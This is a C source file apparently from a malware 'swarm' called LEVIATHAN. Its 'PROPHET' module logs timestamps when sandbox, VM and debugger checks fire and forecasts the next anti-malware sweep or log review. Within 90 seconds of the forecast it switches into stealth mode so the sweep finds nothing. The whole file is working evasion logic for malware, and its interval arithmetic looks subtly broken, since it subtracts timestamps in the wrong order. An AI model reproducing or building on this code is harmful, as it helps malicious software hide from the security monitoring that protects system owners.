/*
 * LEVIATHAN — PROPHET (Tier 13, Special)
 * Predictive timing analyzer. Uses a "seasonal naive" forecaster over
 * the last PROPHET_HISTORY anomaly-tick timestamps to project the
 * next anti-malware sweep / log review window, and shifts the swarm
 * into MODE_STEALTH within 90 s of an anticipated sweep so the actual
 * sweep sees nothing.
 */

#include "../include/roles.h"
#include "../include/platform.h"

#define PROPHET_HISTORY  32

static u64  g_prophet_times[PROPHET_HISTORY];
static u32  g_prophet_idx;
static u8   g_prophet_init;

static u64 predict_next_event(void) {
    u32 n = g_prophet_idx < PROPHET_HISTORY ? g_prophet_idx : PROPHET_HISTORY;
    if (n < 2) return 0;

    u64 last  = g_prophet_times[(g_prophet_idx - 1) % PROPHET_HISTORY];
    u64 sum_dt = 0;
    for (u32 i = 1; i < n; i++) {
        u64 cur  = g_prophet_times[(g_prophet_idx - 1 - i + PROPHET_HISTORY) % PROPHET_HISTORY];
        u64 prev = g_prophet_times[(g_prophet_idx - i     + PROPHET_HISTORY) % PROPHET_HISTORY];
        sum_dt += (cur - prev);
    }
    u64 mean_dt = sum_dt / (n - 1);
    return last + mean_dt;
}

void lv_role_prophet(void) {
    float features[4] = {
        (float)g_state.is_debugged,
        (float)g_state.is_vm,
        (float)g_state.is_sandbox,
        (float)g_state.is_hypervisor
    };
    float score = lv_ai_anomaly_check(features);

    if (score > 0.5f) {
        g_prophet_times[g_prophet_idx % PROPHET_HISTORY] = lv_plat_now_ms();
        g_prophet_idx++;
        g_prophet_init = 1;
    }

    if (!g_prophet_init) return;

    u64 predicted = predict_next_event();
    if (predicted == 0) return;

    u64 now = lv_plat_now_ms();
    if (predicted <= now) return;

    if (predicted - now < 90000 && g_state.mode == MODE_ACTIVE) {
        g_state.mode = MODE_STEALTH;
    }
}
